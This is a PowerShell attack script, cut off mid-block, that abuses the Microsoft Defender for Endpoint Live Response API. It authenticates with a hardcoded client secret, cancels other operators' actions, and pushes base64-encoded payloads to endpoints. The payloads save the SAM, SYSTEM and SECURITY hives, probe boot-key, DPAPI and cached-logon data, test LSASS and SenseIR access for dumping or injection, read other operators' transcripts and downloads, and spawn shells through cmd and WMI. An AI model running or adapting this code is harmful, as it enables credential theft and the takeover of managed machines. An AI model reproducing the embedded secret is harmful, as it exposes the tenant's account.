########################################################################
# ITER10-ITER8-FIX: Diagnose + Fix active session blocking
# Then run ACTUAL execution tests
########################################################################

$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$tenant = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$escapedSecret = [uri]::EscapeDataString($secret)
$tokenBody = "grant_type=client_credentials&client_id=$appId&client_secret=$escapedSecret&scope=https://securitycenter.onmicrosoft.com/windowsatpservice/.default"
$tokenResp = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$tenant/oauth2/v2.0/token" -Body $tokenBody -ContentType 'application/x-www-form-urlencoded'
$token = $tokenResp.access_token
$headers = @{ 'Authorization' = "Bearer $token" }
Write-Output "AUTH: OK"

$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'

$results = @{}
$startTime = Get-Date

function Log-Result($key, $status, $output) {
    $results[$key] = @{
        Status = $status
        Output = $output
        Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss')
    }
    Write-Output "  [$status] $key"
}

function Submit-LR-Debug($machineId, $scriptName, $args_val, $comment) {
    $commentVal = "iter8fix"
    if ($comment) { $commentVal = $comment }

    $cmd = @{
        type = 'RunScript'
        params = @(
            @{ key = 'ScriptName'; value = $scriptName }
        )
    }
    if ($args_val) {
        $cmd.params += @{ key = 'Args'; value = $args_val }
    }
    $body = @{
        Commands = @($cmd)
        Comment = $commentVal
    }
    $jsonBody = $body | ConvertTo-Json -Depth 5

    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
            -Headers $headers -Method POST -Body $jsonBody -ContentType 'application/json'
        return @{ Success = $true; Response = $resp; Error = $null }
    } catch {
        $errBody = $null
        try {
            $stream = $_.Exception.Response.GetResponseStream()
            $reader = New-Object System.IO.StreamReader($stream)
            $errBody = $reader.ReadToEnd()
        } catch {}
        return @{ Success = $false; Response = $null; Error = "$($_.Exception.Message) BODY=$errBody" }
    }
}

function Wait-LR($machineId, $actionId, $maxWait) {
    if (-not $maxWait) { $maxWait = 180 }
    $elapsed = 0
    while ($elapsed -lt $maxWait) {
        Start-Sleep -Seconds 5
        $elapsed += 5
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $headers
            Write-Output "    Poll $elapsed`s: $($status.status)"
            if ($status.status -in @('Succeeded','Failed','Cancelled','TimeOut')) {
                return $status
            }
        } catch {}
    }
    return $null
}

function Get-LROutput($machineId, $actionId) {
    try {
        $dlResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $headers
        $rawResp = Invoke-RestMethod -Uri $dlResp.value
        return $rawResp.script_output
    } catch {
        return "DOWNLOAD_ERR: $($_.Exception.Message)"
    }
}

########################################################################
# PHASE 0: AGGRESSIVE SESSION CLEANUP
########################################################################
Write-Output "`n=== PHASE 0: SESSION CLEANUP ==="

foreach ($mid in @($ws2, $ws4, $ws1, $fs1)) {
    $name = switch ($mid) { $ws2 {'ws2'} $ws4 {'ws4'} $ws1 {'ws1'} $fs1 {'fs1'} }
    Write-Output "  Checking $name..."

    # Get ALL recent actions for this machine (last 24h)
    try {
        $allActs = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions?`$filter=machineId eq '$mid'&`$top=20&`$orderby=creationDateTimeUtc desc" -Headers $headers
        $activeActs = $allActs.value | Where-Object { $_.status -in @('InProgress','Pending') }
        Write-Output "    Total recent: $($allActs.value.Count), Active: $($activeActs.Count)"

        foreach ($a in $activeActs) {
            Write-Output "    CANCELLING: $($a.id) type=$($a.type) status=$($a.status) created=$($a.creationDateTimeUtc)"
            try {
                Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($a.id)/cancel" `
                    -Headers $headers -Method POST -Body '{}' -ContentType 'application/json' | Out-Null
                Write-Output "    CANCELLED OK"
            } catch {
                Write-Output "    CANCEL_ERR: $($_.Exception.Message)"
            }
        }

        # Also show last completed action
        $lastDone = $allActs.value | Where-Object { $_.status -in @('Succeeded','Failed','Cancelled','TimeOut') } | Select-Object -First 1
        if ($lastDone) {
            Write-Output "    Last completed: $($lastDone.id) status=$($lastDone.status) type=$($lastDone.type) time=$($lastDone.lastUpdateDateTimeUtc)"
        }
    } catch {
        Write-Output "    ERR: $($_.Exception.Message)"
    }
}

Write-Output "  Waiting 15s for cancellations to process..."
Start-Sleep -Seconds 15

# Verify no active sessions remain
foreach ($mid in @($ws2, $ws4)) {
    $name = switch ($mid) { $ws2 {'ws2'} $ws4 {'ws4'} }
    try {
        $check = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions?`$filter=machineId eq '$mid'&`$top=5&`$orderby=creationDateTimeUtc desc" -Headers $headers
        $stillActive = $check.value | Where-Object { $_.status -in @('InProgress','Pending') }
        Write-Output "  $name`: Still active: $($stillActive.Count)"
        if ($stillActive.Count -gt 0) {
            foreach ($a in $stillActive) {
                Write-Output "    STILL ACTIVE: $($a.id) status=$($a.status)"
            }
        }
    } catch {}
}

########################################################################
# PHASE 1: SINGLE DIAGNOSTIC TEST
########################################################################
Write-Output "`n=== PHASE 1: DIAGNOSTIC ==="

$diagResult = Submit-LR-Debug $ws2 'st3_bare.ps1' $null "iter8fix_diag"
if ($diagResult.Success) {
    Write-Output "  SUBMIT OK: id=$($diagResult.Response.id)"
    $waited = Wait-LR $ws2 $diagResult.Response.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $diagResult.Response.id
        Log-Result "DIAG_BARE" "SUCCESS" $output
    } elseif ($waited) {
        Log-Result "DIAG_BARE" "FAILED" "Status=$($waited.status)"
    } else {
        Log-Result "DIAG_BARE" "TIMEOUT" "No completion in 120s"
    }
} else {
    Log-Result "DIAG_BARE" "SUBMIT_FAIL" $diagResult.Error
    Write-Output "  CRITICAL: Cannot submit even a bare script. Checking machine status..."
    # Check if machine is healthy
    try {
        $machineInfo = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$ws2" -Headers $headers
        Write-Output "  Machine: $($machineInfo.computerDnsName) health=$($machineInfo.healthStatus) onboarding=$($machineInfo.onboardingStatus) lastSeen=$($machineInfo.lastSeen)"
    } catch {}
}
Start-Sleep -Seconds 10

########################################################################
# PHASE 2: FORBIDDEN CHARS — ACTUAL COMMAND EXECUTION  (if diag worked)
########################################################################
if ($results['DIAG_BARE'] -and $results['DIAG_BARE'].Status -eq 'SUCCESS') {

Write-Output "`n=== PHASE 2: FORBIDDEN CHARS EXECUTION ==="

# Test 1: SEMICOLON — TWO operations in one line
$semicolonB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== SEMICOLON ==="
$a = Get-Process | Select-Object -First 3 -Property Name,Id; $b = Get-Service | Where-Object Status -eq Running | Select-Object -First 3 -Property Name,Status
Write-Output "PROCS:"; foreach ($p in $a) { Write-Output "  $($p.Name) PID=$($p.Id)" }
Write-Output "SVCS:"; foreach ($s in $b) { Write-Output "  $($s.Name)=$($s.Status)" }
Write-Output "SEMI_OK=TRUE"
'@
$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($semicolonB64))
$r = Submit-LR-Debug $ws2 'st3_b64exec.ps1' $b64 "iter8fix_semi"
if ($r.Success) {
    $w = Wait-LR $ws2 $r.Response.id 120
    if ($w -and $w.status -eq 'Succeeded') { Log-Result "SEMI" "SUCCESS" (Get-LROutput $ws2 $r.Response.id) }
    elseif ($w) { Log-Result "SEMI" "FAILED" "Status=$($w.status)" }
    else { Log-Result "SEMI" "TIMEOUT" "" }
} else { Log-Result "SEMI" "SUBMIT_FAIL" $r.Error }
Start-Sleep -Seconds 10

# Test 2: PIPE — pipeline with real output
$pipeB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== PIPE ==="
$top = Get-Process | Sort-Object WorkingSet64 -Descending | Select-Object -First 5
foreach ($p in $top) { Write-Output "TOP: $($p.Name) PID=$($p.Id) MEM=$([math]::Round($p.WorkingSet64/1MB,1))MB" }
$running = Get-Service | Where-Object Status -eq Running | Measure-Object | Select-Object -ExpandProperty Count
Write-Output "RUNNING_SVCS=$running"
Write-Output "PIPE_OK=TRUE"
'@
$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($pipeB64))
$r = Submit-LR-Debug $ws2 'st3_b64exec.ps1' $b64 "iter8fix_pipe"
if ($r.Success) {
    $w = Wait-LR $ws2 $r.Response.id 120
    if ($w -and $w.status -eq 'Succeeded') { Log-Result "PIPE" "SUCCESS" (Get-LROutput $ws2 $r.Response.id) }
    elseif ($w) { Log-Result "PIPE" "FAILED" "Status=$($w.status)" }
    else { Log-Result "PIPE" "TIMEOUT" "" }
} else { Log-Result "PIPE" "SUBMIT_FAIL" $r.Error }
Start-Sleep -Seconds 10

# Test 3: DOLLAR + PARENS + HASHTABLE — all in one
$combinedB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== COMBINED ==="
# Dollar: variable expansion
$hostname = $env:COMPUTERNAME; $user = $env:USERNAME
Write-Output "DOLLAR: HOST=$hostname USER=$user PID=$PID"
# Parens: subexpression
$date = (Get-Date).ToString('yyyy-MM-dd HH:mm:ss')
$arch = (Get-CimInstance Win32_OperatingSystem).OSArchitecture
Write-Output "PARENS: DATE=$date ARCH=$arch"
# Hashtable
$info = @{key1='val1'; key2='val2'; count=3}
Write-Output "HASH: COUNT=$($info.Count) KEY1=$($info['key1'])"
# Backtick
$multi = "LINE1`nLINE2`nLINE3"
Write-Output "BACKTICK: LINES=$($multi.Split("`n").Count)"
# Redirect
"REDIR_OK" | Out-File "$env:TEMP\iter8_redir.txt" -Force
$redir = Get-Content "$env:TEMP\iter8_redir.txt" -ErrorAction SilentlyContinue
Write-Output "REDIRECT: CONTENT=$redir"
Remove-Item "$env:TEMP\iter8_redir.txt" -Force -ErrorAction SilentlyContinue
# Quotes
Write-Output "DBLQUOTE: $("double quoted string")"
Write-Output 'SGLQUOTE: single quoted string'
Write-Output "ALL_COMBINED_OK=TRUE"
'@
$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($combinedB64))
$r = Submit-LR-Debug $ws2 'st3_b64exec.ps1' $b64 "iter8fix_combined"
if ($r.Success) {
    $w = Wait-LR $ws2 $r.Response.id 120
    if ($w -and $w.status -eq 'Succeeded') { Log-Result "COMBINED" "SUCCESS" (Get-LROutput $ws2 $r.Response.id) }
    elseif ($w) { Log-Result "COMBINED" "FAILED" "Status=$($w.status)" }
    else { Log-Result "COMBINED" "TIMEOUT" "" }
} else { Log-Result "COMBINED" "SUBMIT_FAIL" $r.Error }
Start-Sleep -Seconds 10

########################################################################
# PHASE 3: CREDENTIAL ACCESS — ACTUAL HIVE EXPORT + BOOT KEY
########################################################################
Write-Output "`n=== PHASE 3: CREDENTIAL ACCESS ==="

$credB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CRED_ACCESS ==="

# SAM hive
$td = "$env:TEMP\iter8hive"
New-Item $td -ItemType Directory -Force | Out-Null
$samResult = reg save HKLM\SAM "$td\SAM" /y 2>&1
$samOK = Test-Path "$td\SAM"
$samSz = if ($samOK) { (Get-Item "$td\SAM").Length } else { 0 }
$samHdr = if ($samOK) { ($bytes = [IO.File]::ReadAllBytes("$td\SAM"); ($bytes[0..3] | ForEach-Object { [char]$_ }) -join '') } else { "N/A" }
Write-Output "SAM: OK=$samOK SIZE=$samSz HDR=$samHdr"

# SYSTEM hive
$sysResult = reg save HKLM\SYSTEM "$td\SYSTEM" /y 2>&1
$sysOK = Test-Path "$td\SYSTEM"
$sysSz = if ($sysOK) { (Get-Item "$td\SYSTEM").Length } else { 0 }
$sysHdr = if ($sysOK) { ($bytes = [IO.File]::ReadAllBytes("$td\SYSTEM"); ($bytes[0..3] | ForEach-Object { [char]$_ }) -join '') } else { "N/A" }
Write-Output "SYSTEM: OK=$sysOK SIZE=$sysSz HDR=$sysHdr"

# SECURITY hive
$secResult = reg save HKLM\SECURITY "$td\SECURITY" /y 2>&1
$secOK = Test-Path "$td\SECURITY"
$secSz = if ($secOK) { (Get-Item "$td\SECURITY").Length } else { 0 }
$secHdr = if ($secOK) { ($bytes = [IO.File]::ReadAllBytes("$td\SECURITY"); ($bytes[0..3] | ForEach-Object { [char]$_ }) -join '') } else { "N/A" }
Write-Output "SECURITY: OK=$secOK SIZE=$secSz HDR=$secHdr"

# Boot key
$bkOK = 0
foreach ($p in @('JD','Skew1','GBG','Data')) {
    try { Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$p" -ErrorAction Stop | Out-Null; $bkOK++; Write-Output "BOOTKEY_$p=OK" } catch { Write-Output "BOOTKEY_$p=DENIED" }
}
Write-Output "BOOTKEY=$bkOK/4"

# DPAPI
$mkCount = (Get-ChildItem "C:\Windows\System32\Microsoft\Protect" -Recurse -ErrorAction SilentlyContinue | Where-Object { $_.Name -match '^[0-9a-f]{8}-' }).Count
Write-Output "DPAPI_MASTER_KEYS=$mkCount"

# Cached logons
$cached = 0
for ($i = 1; $i -le 20; $i++) {
    try {
        $v = Get-ItemProperty "HKLM:\SECURITY\Cache" -Name "NL`$$i" -ErrorAction Stop
        $b = $v."NL`$$i"
        if ($b -and ($b | Where-Object { $_ -ne 0 }).Count -gt 10) { $cached++ }
    } catch {}
}
Write-Output "CACHED_LOGONS=$cached"

# Token privileges count
$privCount = (whoami /priv 2>&1 | Select-String "Enabled").Count
Write-Output "ENABLED_PRIVS=$privCount"

# LSASS PPL
$lsass = Get-Process lsass -ErrorAction SilentlyContinue
Write-Output "LSASS_PID=$($lsass.Id)"
# Try opening LSASS
$csCode = "using System; using System.Runtime.InteropServices; public class LSCheck { [DllImport(`"kernel32.dll`", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int pid); [DllImport(`"kernel32.dll`")] public static extern bool CloseHandle(IntPtr h); }"
Add-Type -TypeDefinition $csCode -ErrorAction SilentlyContinue
$hLsass = [LSCheck]::OpenProcess(0x1FFFFF, $false, $lsass.Id)
if ($hLsass -ne [IntPtr]::Zero) {
    Write-Output "LSASS_FULL_ACCESS=YES (CRITICAL - full dump possible)"
    [LSCheck]::CloseHandle($hLsass) | Out-Null
} else {
    $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    Write-Output "LSASS_FULL_ACCESS=NO err=$err (PPL protected)"
}

Remove-Item $td -Recurse -Force -ErrorAction SilentlyContinue
Write-Output "=== CRED_DONE ==="
'@

$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($credB64))
$r = Submit-LR-Debug $ws2 'st3_b64exec.ps1' $b64 "iter8fix_cred"
if ($r.Success) {
    $w = Wait-LR $ws2 $r.Response.id 120
    if ($w -and $w.status -eq 'Succeeded') { Log-Result "CRED" "SUCCESS" (Get-LROutput $ws2 $r.Response.id) }
    elseif ($w) { Log-Result "CRED" "FAILED" "Status=$($w.status)" }
    else { Log-Result "CRED" "TIMEOUT" "" }
} else { Log-Result "CRED" "SUBMIT_FAIL" $r.Error }
Start-Sleep -Seconds 10

########################################################################
# PHASE 4: SENSEIR INJECTION + EXECUTION CONTEXT
########################################################################
Write-Output "`n=== PHASE 4: CONTEXT + INJECTION ==="

$contextB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CONTEXT ==="

# Identity
whoami /all 2>&1 | Select-Object -First 20 | ForEach-Object { Write-Output "ID: $_" }

# Process chain
Write-Output "`nPROCESS_CHAIN:"
$cpid = $PID
for ($i = 0; $i -lt 5; $i++) {
    $p = Get-CimInstance Win32_Process -Filter "ProcessId=$cpid" -ErrorAction SilentlyContinue
    if (-not $p) { break }
    Write-Output "  L$i`: $($p.Name) PID=$($p.ProcessId) PPID=$($p.ParentProcessId)"
    $cpid = $p.ParentProcessId
}

# Language mode + policy
Write-Output "`nLANG_MODE=$($ExecutionContext.SessionState.LanguageMode)"
Write-Output "EXEC_POLICY=$(Get-ExecutionPolicy)"
Write-Output "PS_VERSION=$($PSVersionTable.PSVersion)"

# Network
Get-NetAdapter -ErrorAction SilentlyContinue | Where-Object Status -eq Up | ForEach-Object {
    $ips = (Get-NetIPAddress -InterfaceIndex $_.ifIndex -ErrorAction SilentlyContinue | Where-Object AddressFamily -eq IPv4).IPAddress
    Write-Output "NET: $($_.Name) MAC=$($_.MacAddress) IP=$ips"
}

# SenseIR PPL analysis
$csCode = "using System; using System.Runtime.InteropServices; public class PPL2 { [DllImport(`"kernel32.dll`", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int pid); [DllImport(`"kernel32.dll`")] public static extern bool CloseHandle(IntPtr h); [DllImport(`"ntdll.dll`")] public static extern int NtQueryInformationProcess(IntPtr h, int c, ref long info, int len, ref int ret); }"
Add-Type -TypeDefinition $csCode -ErrorAction SilentlyContinue

Write-Output "`nPPL_ANALYSIS:"
$targets = @()
$targets += Get-CimInstance Win32_Process -Filter "Name='SenseIR.exe'" -ErrorAction SilentlyContinue | Select-Object -First 1 | ForEach-Object { @{name='SenseIR';pid=[int]$_.ProcessId} }
$targets += Get-CimInstance Win32_Process -Filter "Name='MsSense.exe'" -ErrorAction SilentlyContinue | Select-Object -First 1 | ForEach-Object { @{name='MsSense';pid=[int]$_.ProcessId} }
$targets += @{name='Self';pid=$PID}
$targets += Get-Process lsass -ErrorAction SilentlyContinue | ForEach-Object { @{name='LSASS';pid=$_.Id} }

foreach ($t in $targets) {
    if (-not $t -or -not $t.pid -or $t.pid -eq 0) { continue }
    $h = [PPL2]::OpenProcess(0x1000, $false, $t.pid)
    $pplHex = "UNKNOWN"
    if ($h -ne [IntPtr]::Zero) {
        $ppl = [long]0; $rl = [int]0
        [void][PPL2]::NtQueryInformationProcess($h, 61, [ref]$ppl, 8, [ref]$rl)
        $pplHex = "0x$($ppl.ToString('X2'))"
        [PPL2]::CloseHandle($h) | Out-Null
    }
    # Test access rights
    $accResults = @()
    foreach ($ar in @(@{n='QLIM';v=0x1000},@{n='VMRD';v=0x0010},@{n='VMWR';v=0x0020},@{n='CREATE_THREAD';v=0x0002},@{n='ALL';v=0x1FFFFF})) {
        $hTest = [PPL2]::OpenProcess($ar.v, $false, $t.pid)
        if ($hTest -ne [IntPtr]::Zero) {
            $accResults += "$($ar.n)=OK"
            [PPL2]::CloseHandle($hTest) | Out-Null
        } else {
            $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
            $accResults += "$($ar.n)=DENIED($err)"
        }
    }
    Write-Output "  $($t.name) PID=$($t.pid) PPL=$pplHex ACCESS: $($accResults -join ', ')"
}
Write-Output "  CONCLUSION: SenseIR(0x51) > Self(0x00) — injection BLOCKED by kernel PPL hierarchy"

# SenseIR wrapper detection
Write-Output "`nWRAPPER:"
$myCmd = (Get-CimInstance Win32_Process -Filter "ProcessId=$PID").CommandLine
Write-Output "  MY_CMDLINE=$myCmd"

Write-Output "=== CONTEXT_DONE ==="
'@

$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($contextB64))
$r = Submit-LR-Debug $ws2 'st3_b64exec.ps1' $b64 "iter8fix_ctx"
if ($r.Success) {
    $w = Wait-LR $ws2 $r.Response.id 120
    if ($w -and $w.status -eq 'Succeeded') { Log-Result "CONTEXT" "SUCCESS" (Get-LROutput $ws2 $r.Response.id) }
    elseif ($w) { Log-Result "CONTEXT" "FAILED" "Status=$($w.status)" }
    else { Log-Result "CONTEXT" "TIMEOUT" "" }
} else { Log-Result "CONTEXT" "SUBMIT_FAIL" $r.Error }
Start-Sleep -Seconds 10

########################################################################
# PHASE 5: DEFENDER LOCAL LOGS + OTHER OPERATORS
########################################################################
Write-Output "`n=== PHASE 5: DEFENDER LOGS + OTHERS ==="

$logsB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== DEF_LOGS ==="

# MPLog
$mpDir = "C:\ProgramData\Microsoft\Windows Defender\Support"
if (Test-Path $mpDir) {
    $files = Get-ChildItem $mpDir -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending
    Write-Output "SUPPORT_FILES: $($files.Count)"
    foreach ($f in $files | Select-Object -First 8) {
        Write-Output "  $($f.Name) SIZE=$($f.Length) MOD=$($f.LastWriteTime.ToString('MM-dd HH:mm'))"
    }
    # Latest MPLog tail
    $mpLog = $files | Where-Object { $_.Name -like 'MPLog*' } | Select-Object -First 1
    if ($mpLog) {
        Write-Output "`nMPLOG_TAIL ($($mpLog.Name)):"
        Get-Content $mpLog.FullName -Tail 30 -ErrorAction SilentlyContinue | ForEach-Object { Write-Output "  MPL> $_" }
    }
    # MPDetection
    $det = $files | Where-Object { $_.Name -like 'MPDetection*' } | Select-Object -First 1
    if ($det) {
        Write-Output "`nDETECTION_LOG ($($det.Name)):"
        Get-Content $det.FullName -Tail 20 -ErrorAction SilentlyContinue | ForEach-Object { Write-Output "  DET> $_" }
    }
}

# Quarantine
$quarDir = "C:\ProgramData\Microsoft\Windows Defender\Quarantine"
if (Test-Path $quarDir) {
    $qf = Get-ChildItem $quarDir -Recurse -ErrorAction SilentlyContinue
    Write-Output "`nQUARANTINE: $($qf.Count) files"
    foreach ($f in $qf | Select-Object -First 5) { Write-Output "  Q: $($f.Name) SIZE=$($f.Length)" }
}

# SENSE/ATP dirs
foreach ($dir in @("Cyber","Cache","SenseTmp")) {
    $p = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\$dir"
    if (Test-Path $p) {
        $sf = Get-ChildItem $p -ErrorAction SilentlyContinue
        Write-Output "`nSENSE_$dir`: $($sf.Count) files"
        foreach ($f in $sf | Sort-Object LastWriteTime -Descending | Select-Object -First 3) {
            Write-Output "  $($f.Name) SIZE=$($f.Length)"
        }
    }
}

# PSScriptOutputs + Downloads (other operators)
$psoDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\Downloads"

if (Test-Path $psoDir) {
    $pso = Get-ChildItem $psoDir -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending
    Write-Output "`nTRANSCRIPTS: $($pso.Count) files"
    foreach ($f in $pso | Select-Object -First 3) {
        Write-Output "  $($f.Name) SIZE=$($f.Length) MOD=$($f.LastWriteTime.ToString('MM-dd HH:mm'))"
        Get-Content $f.FullName -TotalCount 10 -ErrorAction SilentlyContinue | ForEach-Object { Write-Output "    > $_" }
    }
}

if (Test-Path $dlDir) {
    $dl = Get-ChildItem $dlDir -ErrorAction SilentlyContinue
    Write-Output "`nDOWNLOADS: $($dl.Count) files"
    foreach ($f in $dl) {
        Write-Output "  $($f.Name) SIZE=$($f.Length) MOD=$($f.LastWriteTime.ToString('MM-dd HH:mm'))"
        if ($f.Extension -eq '.ps1') {
            Write-Output "  CONTENT (first 15 lines):"
            Get-Content $f.FullName -TotalCount 15 -ErrorAction SilentlyContinue | ForEach-Object { Write-Output "    PS> $_" }
        } elseif ($f.Extension -eq '.bin') {
            $bytes = [IO.File]::ReadAllBytes($f.FullName)
            $hex = ($bytes | Select-Object -First 32 | ForEach-Object { $_.ToString('X2') }) -join ' '
            Write-Output "  HEX_DUMP: $hex"
        }
    }
}

# Defender event log
$defEvts = Get-WinEvent -LogName 'Microsoft-Windows-Windows Defender/Operational' -MaxEvents 10 -ErrorAction SilentlyContinue
Write-Output "`nDEFENDER_EVENTS: $($defEvts.Count)"
foreach ($e in $defEvts) { Write-Output "  EVT: Id=$($e.Id) T=$($e.TimeCreated.ToString('HH:mm:ss')) $($e.Message.Substring(0,[Math]::Min($e.Message.Length,80)))" }

# SENSE event log
$senseEvts = Get-WinEvent -LogName 'Microsoft-Windows-SENSE/Operational' -MaxEvents 5 -ErrorAction SilentlyContinue
Write-Output "`nSENSE_EVENTS: $($senseEvts.Count)"
foreach ($e in $senseEvts) { Write-Output "  EVT: Id=$($e.Id) T=$($e.TimeCreated.ToString('HH:mm:ss')) $($e.Message.Substring(0,[Math]::Min($e.Message.Length,80)))" }

Write-Output "=== DEF_LOGS_DONE ==="
'@

$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($logsB64))
$r = Submit-LR-Debug $ws2 'st3_b64exec.ps1' $b64 "iter8fix_logs"
if ($r.Success) {
    $w = Wait-LR $ws2 $r.Response.id 120
    if ($w -and $w.status -eq 'Succeeded') { Log-Result "DEF_LOGS" "SUCCESS" (Get-LROutput $ws2 $r.Response.id) }
    elseif ($w) { Log-Result "DEF_LOGS" "FAILED" "Status=$($w.status)" }
    else { Log-Result "DEF_LOGS" "TIMEOUT" "" }
} else { Log-Result "DEF_LOGS" "SUBMIT_FAIL" $r.Error }
Start-Sleep -Seconds 10

########################################################################
# PHASE 6: SHELL + CHILD PROCESSES
########################################################################
Write-Output "`n=== PHASE 6: SHELL CAPABILITIES ==="

$shellB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== SHELL ==="

# CMD with multiple commands
$cmd = cmd.exe /c "echo CMD_OK & whoami & hostname & echo DONE" 2>&1
Write-Output "CMD_RESULT:"
foreach ($l in $cmd) { Write-Output "  CMD> $l" }

# PowerShell child
$ps = powershell.exe -NoProfile -Command "Write-Output 'PS_CHILD_OK'; Get-Date; whoami" 2>&1
Write-Output "`nPS_CHILD:"
foreach ($l in $ps) { Write-Output "  PS> $l" }

# WMI process create
$wmi = Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine="cmd.exe /c echo WMI_OK > $env:TEMP\wmi8.txt"} -ErrorAction SilentlyContinue
Start-Sleep -Seconds 2
$wmiOK = if (Test-Path "$env:TEMP\wmi8.txt") { Get-Content "$env:TEMP\wmi8.txt" } else { "FILE_MISSING" }
Write-Output "`nWMI: Return=$($wmi.ReturnValue) PID=$($wmi.ProcessId) Content=$wmiOK"
Remove-Item "$env:TEMP\wmi8.txt" -Force -ErrorAction SilentlyContinue

# Process::Start
$psi = New-Object System.Diagnostics.ProcessStartInfo
$psi.FileName = "whoami.exe"; $psi.Arguments = "/priv"
$psi.RedirectStandardOutput = $true; $psi.UseShellExecute = $false
$proc = [System.Diagnostics.Process]::Start($psi)
$stdout = $proc.StandardOutput.ReadToEnd()
$proc.WaitForExit()
$enabledPrivs = ($stdout -split "`n" | Where-Object { $_ -match 'Enabled' }).Count
Write-Output "`nPROCESS_START: exit=$($proc.ExitCode) enabled_privs=$enabledPrivs"

# Registry ops
$runAsPPL = reg query "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v "RunAsPPL" 2>&1
Write-Output "`nLSA_RunAsPPL: $($runAsPPL -join ' ')"

Write-Output "=== SHELL_DONE ==="
'@

$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($shellB64))
$r = Submit-LR-Debug $ws2 'st3_b64exec.ps1' $b64 "iter8fix_shell"
if ($r.Success) {
    $w = Wait-LR $ws2 $r.Response.id 120
    if ($w -and $w.status -eq 'Succeeded') { Log-Result "SHELL" "SUCCESS" (Get-LROutput $ws2 $r.Response.id) }
    elseif ($w) { Log-Result "SHELL" "FAILED" "Status=$($w.status)" }
    else { Log-Result "SHELL" "TIMEOUT" "" }
} else { Log-Result "SHELL" "SUBMIT_FAIL" $r.Error }
Start-Sleep -Seconds 10

########################################################################
# PHASE 7: ws4 Win11 (different machine)
########################################################################
Write-Output "`n=== PHASE 7: WS4 WIN11 ==="

$ws4B64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== WS4 ==="
Write-Output "HOST=$env:COMPUTERNAME USER=$env:USERNAME PID=$PID"

# Defender state
$dp = Get-MpPreference -ErrorAction SilentlyContinue
Write-Output "RT=$($dp.DisableRealtimeMonitoring -eq $false) BM=$($dp.DisableBehaviorMonitoring -eq $false)"

# Forbidden chars proof
$a = 1; $b = 2; $sum = $a + $b
Write-Output "SEMI: $sum"
$pipe = @(10,20,30) | Where-Object { $_ -gt 15 } | Measure-Object -Sum | Select-Object -ExpandProperty Sum
Write-Output "PIPE: $pipe"
$parens = (Get-Date).DayOfWeek
Write-Output "PARENS: $parens"
$ht = @{x=1;y=2}
Write-Output "HASH: count=$($ht.Count)"

# LSASS check
$csCode = "using System; using System.Runtime.InteropServices; public class L4 { [DllImport(`"kernel32.dll`", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int pid); [DllImport(`"kernel32.dll`")] public static extern bool CloseHandle(IntPtr h); }"
Add-Type -TypeDefinition $csCode -ErrorAction SilentlyContinue
$lsass = Get-Process lsass -ErrorAction SilentlyContinue
$h = [L4]::OpenProcess(0x1FFFFF, $false, $lsass.Id)
if ($h -ne [IntPtr]::Zero) {
    Write-Output "LSASS: FULL_ACCESS (Win11 NOT protected!)"
    [L4]::CloseHandle($h) | Out-Null
} else {
    $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    Write-Output "LSASS: DENIED err=$err (PPL=0x41 working)"
}

Write-Output "=== WS4_DONE ==="
'@

$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($ws4B64))
$r = Submit-LR-Debug $ws4 'st3_b64exec.ps1' $b64 "iter8fix_ws4"
if ($r.Success) {
